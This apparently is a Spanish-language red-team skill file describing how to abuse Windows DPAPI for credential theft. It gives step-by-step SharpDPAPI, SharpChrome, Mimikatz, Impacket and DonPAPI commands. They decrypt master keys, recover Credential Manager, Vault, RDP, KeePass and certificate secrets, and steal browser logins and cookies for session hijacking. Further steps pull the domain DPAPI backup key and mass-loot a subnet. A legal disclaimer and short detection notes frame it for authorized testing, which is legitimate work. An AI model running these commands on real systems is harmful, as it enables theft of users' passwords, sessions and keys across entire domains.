---
name: abuso-de-dpapi-para-acceso-a-credenciales
description: Extraer y descifrar secretos protegidos por DPAPI de Windows (Administrador de credenciales, inicios de sesión del navegador/cookies, credenciales Wi-Fi, claves KeePass) en línea o sin conexión usando SharpDPAPI, SharpChrome, Mimikatz o dpapi.py de Impacket, incluyendo el descifrado a nivel de dominio mediante la clave de respaldo DPAPI. Utilice durante pruebas de penetración autorizadas tras obtener un punto de apoyo o al clasificar blobs DPAPI extraídos de un host.
domain: cybersecurity
subdomain: red-teaming
tags:
- red-team
- acceso-a-credenciales
- dpapi
- sharpdpapi
- post-exploitacion
- active-directory
- windows
- mimikatz
nist_csf:
- DE.CM-01
mitre_attack:
- T1555.004
---
# Abuso de DPAPI para acceso a credenciales

> **Aviso legal:** Esta habilidad es solo para pruebas de penetración autorizadas, interacciones con el equipo rojo y fines educativos. Extraer credenciales de sistemas que no son de su propiedad o que carecen de autorización explícita por escrito para realizar pruebas es ilegal y puede violar las leyes de abuso y fraude informático. Opere siempre dentro de unas reglas de compromiso firmadas y documente cada acción.

## Descripción general

La API de Protección de Datos de Windows (DPAPI) es el servicio de cifrado simétrico integrado en el sistema operativo que las aplicaciones utilizan para proteger secretos en reposo: credenciales guardadas de RDP y Windows Credential Manager, credenciales web y Wi-Fi en Credential Vault, inicios de sesión y cookies guardados en el navegador (Chrome/Edge), claves KeePass, claves privadas de certificados y contraseñas de tareas programadas. DPAPI deriva una **clave maestra** por usuario (o por máquina) a partir de la contraseña del usuario (o el secreto de la cuenta de la máquina), y esa clave maestra cifra "blobs DPAPI" individuales. Las claves maestras cifradas se encuentran en `%APPDATA%\Microsoft\Protect\<SID>\` (usuario) y `%WINDIR%\System32\Microsoft\Protect\` (máquina).

Los miembros del equipo rojo abusan de DPAPI para recuperar secretos en texto sin formato después de establecerse, asignando a MITRE ATT&CK **T1555.004 (Credenciales de almacenes de contraseñas: Administrador de credenciales de Windows)**. Hay tres rutas principales de descifrado:

1. **En línea/basado en contexto**: ejecutándose como el usuario de destino, las API DPAPI (` CryptUnprotectData `) descifran de forma transparente los blobs del usuario. El indicador `/unprotect ` de SharpDPAPI usa esto.
2. **Sin conexión con la contraseña de usuario o el hash NTLM**: descifre las claves maestras del usuario con `/password:` o `/ntlm:`, luego descifre los blobs sin conexión (ideal para archivos clasificados extraídos de un host).
3. **En todo el dominio con la clave de respaldo DPAPI**: los administradores de dominio pueden extraer la clave de respaldo RSA DPAPI del dominio (`.pvk `) una vez y luego descifrar las claves maestras de *cualquier* usuario del dominio para siempre, en línea o sin conexión, con `/pvk:`.

Las herramientas canónicas son **SharpDPAPI** (GhostPack, un puerto C# de la funcionalidad Mimikatz DPAPI) para Windows, **SharpChrome** para secretos del navegador y **Mimikatz** (` dpapi::*`) como implementación original. En Linux, ` dpapi.py ` y ` donpapi ` de Impacket realizan una clasificación remota/fuera de línea.

## Cuándo utilizar

- Después de comprometer un host de Windows donde el usuario guardó RDP, credenciales del navegador o de la bóveda que vale la pena recolectar para el movimiento lateral.
- Cuando tienes la contraseña de un usuario o el hash NTLM y quieres descifrar sus secretos protegidos por DPAPI- sin conexión.
- Cuando tiene administrador de dominio y desea obtener la clave de respaldo DPAPI del dominio para descifrar los datos protegidos de cualquier usuario en todo el patrimonio.
- Al clasificar directorios ` Credentials `, ` Vault ` o ` Protect ` exfiltrados de imágenes de disco.
- Durante los ejercicios del equipo morado para validar la detección del acceso a la clave maestra DPAPI y las lecturas de la carpeta LSASS/Protect.

## Requisitos previos

- Un punto de apoyo autorizado (sesión interactiva, baliza o administrador remoto) en el host de Windows de destino.
- Conocimiento del SID del usuario de destino y uno de: la sesión del usuario, la contraseña, el hash NTLM o los derechos de administrador de dominio para la clave de respaldo.
- Herramientas (compilar desde el código fuente o usar binarios de lanzamiento; obtener solo de fuentes oficiales):

```bash
# SharpDPAPI / SharpChrome (GhostPack) — build with Visual Studio / msbuild
git clone https://github.com/GhostPack/SharpDPAPI.git
# Open SharpDPAPI.sln and build Release, or:
msbuild SharpDPAPI.sln /p:Configuration=Release

# Mimikatz (original DPAPI implementation)
# https://github.com/gentilkiwi/mimikatz/releases

# Linux remote/offline triage (Impacket)
pipx install impacket            # provides dpapi.py / impacket-dpapi
pipx install donpapi             # https://github.com/login-securite/DonPAPI
```
## Objetivos

- Clasificar un host para blobs de credenciales, almacenes, RDP y certificados protegidos con DPAPI-.
- Descifrar claves maestras de usuario en línea (`/unprotect `), con una contraseña/hash o con la clave de respaldo del dominio.
- Recuperar secretos de Credential Manager y Vault en texto sin formato.
- Extraiga los inicios de sesión y las cookies guardados en el navegador con SharpChrome.
- Obtenga y reutilice la clave de respaldo del dominio DPAPI para descifrar todo el patrimonio.

## MITRE ATT&CK Mapeo

| Identificación de la técnica | Nombre | Táctica | Relevancia |
|--------------|------|--------|-----------|
| T1555.004 | Credenciales de almacenes de contraseñas: Administrador de credenciales de Windows | Acceso a credenciales | DPAPI protege las entradas de Credential Manager/Vault; al descifrar claves maestras y blobs se recuperan estas credenciales almacenadas. |
| T1555.003 | Credenciales de almacenes de contraseñas: Credenciales de navegadores web | Acceso a credenciales | SharpChrome descifra los inicios de sesión, las cookies y las claves de estado protegidos por Chrome/Edge con DPAPI-. |
| T1003 | Vuelco de credenciales del sistema operativo | Acceso a credenciales | La extracción de claves maestras/claves de respaldo es una forma de volcado de material de credenciales. |

## Flujo de trabajo

### 1. Clasificar el host para los blobs DPAPI

Ejecute el comando SharpDPAPI ` triage ` en el contexto del usuario para enumerar y (cuando sea posible) descifrar automáticamente credenciales, bóvedas, RDG/RDP y certificados:

```powershell
# Online triage in the current user's context (uses CryptUnprotectData)
SharpDPAPI.exe triage /unprotect

# Machine triage (requires local admin / SYSTEM) for machine-scoped blobs
SharpDPAPI.exe machinetriage
```
### 2. Descifrar claves maestras de usuario sin conexión (contraseña o hash NTLM)

Si mantiene la contraseña o el hash del usuario, descifre sus claves maestras en una asignación `{GUID}:SHA1 ` que pueda reutilizar en blobs individuales:

```powershell
# Decrypt all of the current/specified user's master keys with the password
SharpDPAPI.exe masterkeys /password:CorrectHorseBatteryStaple

# Decrypt master keys with the user's NTLM hash instead of the password
SharpDPAPI.exe masterkeys /ntlm:cc36cf7a8514893efccd332446158b1a

# Output is GUID:SHA1 lines — feed them to credentials/vaults commands
```
### 3. Recuperar los secretos de Credential Manager y Vault

Utilice la asignación de clave maestra descifrada (o `/pvk:`) para descifrar las credenciales almacenadas y las entradas de la bóveda:

```powershell
# Decrypt Credential Manager blobs with a GUID:SHA1 mapping
SharpDPAPI.exe credentials {GUID1}:SHA1 {GUID2}:SHA1

# Or point at a target Credentials folder and decrypt with the domain backup key
SharpDPAPI.exe credentials /target:C:\Users\bob\AppData\Local\Microsoft\Credentials\ /pvk:backupkey.pvk

# Decrypt Credential Vault entries
SharpDPAPI.exe vaults /pvk:backupkey.pvk
```
### 4. Descifrar RDP, KeePass y secretos de certificados

```powershell
# Saved RDCMan.settings RDP passwords (current user context)
SharpDPAPI.exe rdg /unprotect

# KeePass DPAPI-protected master keys
SharpDPAPI.exe keepass /unprotect

# Certificate private keys (export usable .pem with /showall for all stores)
SharpDPAPI.exe certificates /unprotect /showall
```
### 5. Extraiga las credenciales del navegador con SharpChrome

SharpChrome descifra los inicios de sesión y las cookies de Chrome/Edge. Modern Chromium utiliza una "clave de estado" vinculada a la aplicación que SharpChrome resuelve a través de DPAPI:

```powershell
# Decrypt saved logins for the current user
SharpChrome.exe logins /unprotect

# Decrypt cookies (useful for session hijacking) in a target folder
SharpChrome.exe cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Network\Cookies" /pvk:backupkey.pvk

# Resolve the AES state key explicitly
SharpChrome.exe statekeys /unprotect
```
### 6. Obtenga la clave de respaldo del dominio DPAPI (Administrador del dominio)

Con Domain Admin, recupere la clave privada de respaldo RSA DPAPI del dominio una vez. Esta clave descifra las claves maestras de cada usuario del dominio de forma indefinida:

```powershell
# Pull and save the domain backup key as a .pvk via the MS-BKRP RPC interface
SharpDPAPI.exe backupkey /server:dc01.corp.local /file:backupkey.pvk
```
Luego, descifre las claves maestras de cualquier usuario sin conexión:

```powershell
SharpDPAPI.exe masterkeys /pvk:backupkey.pvk /target:C:\Users\alice\AppData\Roaming\Microsoft\Protect\
```
### 7. Triaje remoto/basado en Linux (Impacket/DonPAPI)

Desde una caja de operador de Linux, recopile y descifre secretos de DPAPI entre hosts:

```bash
# Decrypt a single masterkey file with Impacket using the domain backup key
impacket-dpapi masterkey -file <masterkey_file> -pvk backupkey.pvk

# Decrypt a credential blob with the recovered masterkey
impacket-dpapi credential -file <cred_blob> -key 0x<decrypted_masterkey>

# Mass remote DPAPI looting across hosts with DonPAPI
donpapi collect -u alice -p 'Password123!' -d corp.local --target 10.0.0.0/24
```
## Herramientas y recursos

| Herramienta | Propósito | Enlace |
|------|---------|------|
| SharpDPAPI | Clasificación/descifrado de Windows DPAPI (C#) | https://github.com/GhostPack/SharpDPAPI |
| SharpChrome | Inicios de sesión/cookies/descifrado de claves de estado de Chromium | https://github.com/GhostPack/SharpDPAPI |
| Mimikatz | Implementación original de DPAPI (` dpapi::*`) | https://github.com/gentilkiwi/mimikatz |
| Paquete dpapi.py | Descifrado DPAPI remoto/sin conexión (Python) | https://github.com/fortra/impacket |
| DonPAPI | Saqueo remoto masivo DPAPI | https://github.com/login-securite/DonPAPI |
| HackTricks DPAPI | Referencia técnica | https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/dpapi-extracting-passwords.html |

## Detección y notas de OPSEC

- El acceso mediante clave maestra y las lecturas de `\Microsoft\Protect\` y `\Microsoft\Credentials\` son detectables; ` backupkey ` desencadena una llamada MS-BKRP RPC al DC.
- La ruta `/unprotect ` (en línea) es la opción de host único más sigilosa, pero solo funciona como usuario en vivo.
- Los defensores deben monitorear el acceso del proceso Sysmon a LSASS y el acceso anormal a las carpetas Proteger/Credenciales (DE.CM-01).

## Criterios de validación

- [ ] Host clasificado con ` SharpDPAPI triage ` / ` machinetriage `.
- [] Claves maestras de usuario descifradas mediante `/unprotect `, `/password:`, `/ntlm:` o `/pvk:`.
- [] Secretos de Credential Manager y Vault recuperados.
- [] RDP / KeePass / secretos de certificado extraídos cuando estén presentes.
- [] Inicios de sesión/cookies del navegador descifrados con SharpChrome.
- [] Clave de copia de seguridad del dominio DPAPI recuperada con el administrador del dominio (si está dentro del alcance) y reutilizada sin conexión.
- [] Todos los secretos recuperados documentados con el host/usuario de origen y la adherencia a ROE confirmada.